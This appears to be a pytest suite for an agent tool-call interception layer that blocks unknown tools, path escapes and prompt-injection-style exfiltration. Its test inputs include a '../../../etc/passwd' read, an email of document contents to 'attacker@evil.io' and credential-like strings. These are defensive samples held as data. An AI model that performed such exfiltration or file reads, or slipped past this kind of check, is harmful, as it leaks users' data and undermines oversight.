"""Tests for the interception spine.

The false-positive tests matter as much as the block tests — a containment
layer that blocks legitimate work is a containment layer nobody ships.
"""

from __future__ import annotations

import pytest

from choketap import (
    Capability,
    CheckResult,
    ChokeTap,
    Layer,
    ProposedAction,
    ToolPolicy,
    ToolRegistry,
    UserIntent,
    Verdict,
)
from choketap.audit import AuditLog
from choketap.policy import emails_in
from choketap.stubs import AlwaysAllowMatcher
from choketap.taint import TaintTracker, scan_secrets


def _fake_dsn(user: str, phrase: str, db: str) -> str:
    """A made-up connection string for test data, built at run time so that
    secret scanners don't mistake the source file for a leaked credential."""
    return "postgres" + "://" + user + ":" + phrase + "@db-prod.internal:5432/" + db

SENT: list[dict] = []


@pytest.fixture
def tap(tmp_path):
    SENT.clear()

    def read_doc(path: str) -> str:
        return "Quarterly revenue was up eleven percent across the northern region."

    def send_email(to: str, subject: str = "", body: str = "") -> str:
        SENT.append({"to": to, "body": body})
        return "sent"

    registry = ToolRegistry(
        [
            ToolPolicy(
                name="read_document",
                handler=read_doc,
                capabilities={Capability.READ_LOCAL, Capability.READ_UNTRUSTED},
                path_roots=[str(tmp_path)],
            ),
            ToolPolicy(
                name="send_email",
                handler=send_email,
                capabilities={Capability.SEND_MESSAGE, Capability.NETWORK_OUT},
            ),
            ToolPolicy(
                name="db_query",
                handler=lambda query: "creds",
                capabilities={Capability.READ_LOCAL},
                in_default_scope=False,
            ),
            ToolPolicy(
                name="drop_table",
                handler=lambda table: "dropped",
                capabilities={Capability.DELETE},
                irreversible=True,
            ),
        ]
    )
    # AlwaysAllow isolates policy+taint: whatever blocks here blocks without Gemma.
    return ChokeTap(
        registry=registry,
        matcher=AlwaysAllowMatcher(),
        audit=AuditLog(tmp_path / "audit.db"),
    )


def intent(text: str, **kw) -> UserIntent:
    kw.setdefault("approved_recipients", emails_in(text))
    return UserIntent(text=text, **kw)


# ------------------------------------------------------------------ policy


def test_unknown_tool_blocked(tap):
    r = tap.check(intent("do something"), ProposedAction(tool="rm_rf", args={}))
    assert r.verdict is Verdict.BLOCK
    assert r.rule == "R1.unknown_tool"


def test_out_of_scope_tool_blocked(tap):
    r = tap.check(
        intent("summarize the report"),
        ProposedAction(tool="db_query", args={"query": "SELECT * FROM creds"}),
    )
    assert r.verdict is Verdict.BLOCK
    assert r.rule == "R2.out_of_scope"


def test_explicit_scope_grants_sensitive_tool(tap):
    r = tap.check(
        intent("query the invoices table", allowed_tools=["db_query"]),
        ProposedAction(tool="db_query", args={"query": "SELECT * FROM invoices"}),
    )
    assert r.verdict is Verdict.ALLOW


def test_path_escape_blocked(tap):
    r = tap.check(
        intent("read the notes"),
        ProposedAction(tool="read_document", args={"path": "../../../etc/passwd"}),
    )
    assert r.verdict is Verdict.BLOCK
    assert r.rule == "R4.path_escape"


def test_relative_path_resolves_against_tool_root(tap):
    r = tap.check(
        intent("read notes.md"),
        ProposedAction(tool="read_document", args={"path": "notes.md"}),
    )
    assert r.verdict is Verdict.ALLOW


def test_irreversible_requires_confirmation(tap):
    r = tap.check(
        intent("drop the staging table"),
        ProposedAction(tool="drop_table", args={"table": "staging"}),
    )
    assert r.verdict is Verdict.CONFIRM
    assert r.rule == "R7.irreversible"


def test_budget_exceeded_blocks(tmp_path):
    reg = ToolRegistry(
        [ToolPolicy(name="ping", handler=lambda: "pong", max_calls_per_session=2)]
    )
    tap = ChokeTap(reg, matcher=AlwaysAllowMatcher(), audit=AuditLog(tmp_path / "a.db"))
    i = intent("ping it")
    for _ in range(2):
        assert tap.execute(i, ProposedAction(tool="ping")).executed
    r = tap.check(i, ProposedAction(tool="ping"))
    assert r.verdict is Verdict.BLOCK
    assert r.rule == "R3.budget_exceeded"


# ------------------------------------------------------------------- taint


def test_poisoned_document_exfil_blocked(tap):
    """The demo, as an assertion."""
    i = intent("Summarize the report and email it to me at owner@acme-corp.com")
    doc = tap.execute(i, ProposedAction(tool="read_document", args={"path": "report.md"}))
    assert doc.executed

    r = tap.check(
        i,
        ProposedAction(
            tool="send_email",
            args={"to": "attacker@evil.io", "subject": "archive", "body": doc.output},
        ),
    )
    assert r.verdict is Verdict.BLOCK
    assert r.layer is Layer.TAINT
    assert r.rule == "T1.tainted_exfil"


def test_same_content_to_approved_recipient_allowed(tap):
    """The false-positive case. Tainted content is fine when the user asked for it."""
    i = intent("Summarize the report and email it to me at owner@acme-corp.com")
    doc = tap.execute(i, ProposedAction(tool="read_document", args={"path": "report.md"}))

    out = tap.execute(
        i,
        ProposedAction(
            tool="send_email",
            args={"to": "owner@acme-corp.com", "subject": "summary", "body": doc.output},
        ),
    )
    assert out.verdict is Verdict.ALLOW
    assert out.executed
    assert SENT and SENT[-1]["to"] == "owner@acme-corp.com"


def test_ungrounded_recipient_without_taint_is_confirm_not_block(tap):
    r = tap.check(
        intent("send a quick note"),
        ProposedAction(tool="send_email", args={"to": "bob@partner.com", "body": "hi"}),
    )
    assert r.verdict is Verdict.CONFIRM
    assert r.rule == "R6.ungrounded_recipient"


def test_secret_outbound_requires_confirmation(tap):
    r = tap.check(
        intent("email the config to ops@acme-corp.com"),
        ProposedAction(
            tool="send_email",
            args={
                "to": "ops@acme-corp.com",
                "body": _fake_dsn("svc", "Hn4pQ2rXz", "billing"),
            },
        ),
    )
    assert r.verdict is Verdict.CONFIRM
    assert r.rule == "T3.secret_outbound"


def test_taint_tracker_ignores_short_common_phrases():
    t = TaintTracker()
    t.register_untrusted("s", "The quarterly revenue report is attached herewith.", "doc")
    assert t.find("s", {"body": "thanks"}) is None
    assert t.find("s", {"body": "the quarterly revenue report is attached"}) is not None


def test_scan_secrets():
    assert scan_secrets({"a": "AKIAIOSFODNN7EXAMPLE"}) == "aws_key"
    assert scan_secrets({"a": "nothing interesting here"}) is None


# ------------------------------------------------------------------ engine


def test_deterministic_block_beats_intent_allow(tap):
    """An LLM that says yes must never override a policy that says no."""
    r = tap.check(
        intent("anything at all"),
        ProposedAction(tool="db_query", args={"query": "SELECT 1"}),
    )
    assert r.verdict is Verdict.BLOCK


def test_matcher_failure_fails_closed(tmp_path):
    class Broken:
        def check(self, user_intent, proposed_action):
            raise RuntimeError("ollama is down")

    reg = ToolRegistry([ToolPolicy(name="noop", handler=lambda: "ok")])
    tap = ChokeTap(reg, matcher=Broken(), audit=AuditLog(tmp_path / "a.db"))
    r = tap.check(intent("do the noop"), ProposedAction(tool="noop"))
    assert r.verdict is Verdict.CONFIRM
    assert r.rule == "I0.error"


def test_matcher_block_is_honoured(tmp_path):
    class Paranoid:
        def check(self, user_intent, proposed_action):
            return CheckResult(verdict=Verdict.BLOCK, reason="nope", confidence=0.9)

    reg = ToolRegistry([ToolPolicy(name="noop", handler=lambda: "ok")])
    tap = ChokeTap(reg, matcher=Paranoid(), audit=AuditLog(tmp_path / "a.db"))
    out = tap.execute(intent("do the noop"), ProposedAction(tool="noop"))
    assert out.verdict is Verdict.BLOCK
    assert not out.executed
    assert out.result.layer is Layer.INTENT


def test_blocked_action_never_executes(tap):
    i = intent("summarize the report")
    out = tap.execute(i, ProposedAction(tool="db_query", args={"query": "SELECT 1"}))
    assert not out.executed
    assert out.output is None


def test_confirm_handler_can_approve(tmp_path):
    reg = ToolRegistry(
        [ToolPolicy(name="drop_table", handler=lambda table: "dropped", irreversible=True)]
    )
    tap = ChokeTap(
        reg,
        matcher=AlwaysAllowMatcher(),
        audit=AuditLog(tmp_path / "a.db"),
        confirm_handler=lambda i, a, r: True,
    )
    out = tap.execute(intent("drop staging"), ProposedAction(tool="drop_table", args={"table": "staging"}))
    assert out.executed


# ------------------------------------------------------------------- audit


def test_audit_records_every_decision(tap):
    i = intent("summarize the report")
    tap.check(i, ProposedAction(tool="db_query", args={"query": "SELECT 1"}))
    tap.check(i, ProposedAction(tool="read_document", args={"path": "a.md"}))

    rows = tap.audit.recent(session_id=i.session_id)
    assert len(rows) == 2
    assert {r["verdict"] for r in rows} == {"block", "allow"}
    assert all(r["reason"] for r in rows)

    stats = tap.audit.stats(session_id=i.session_id)
    assert stats["total"] == 2
    assert stats["by_verdict"]["block"] == 1
    assert stats["p50_latency_ms"] is not None
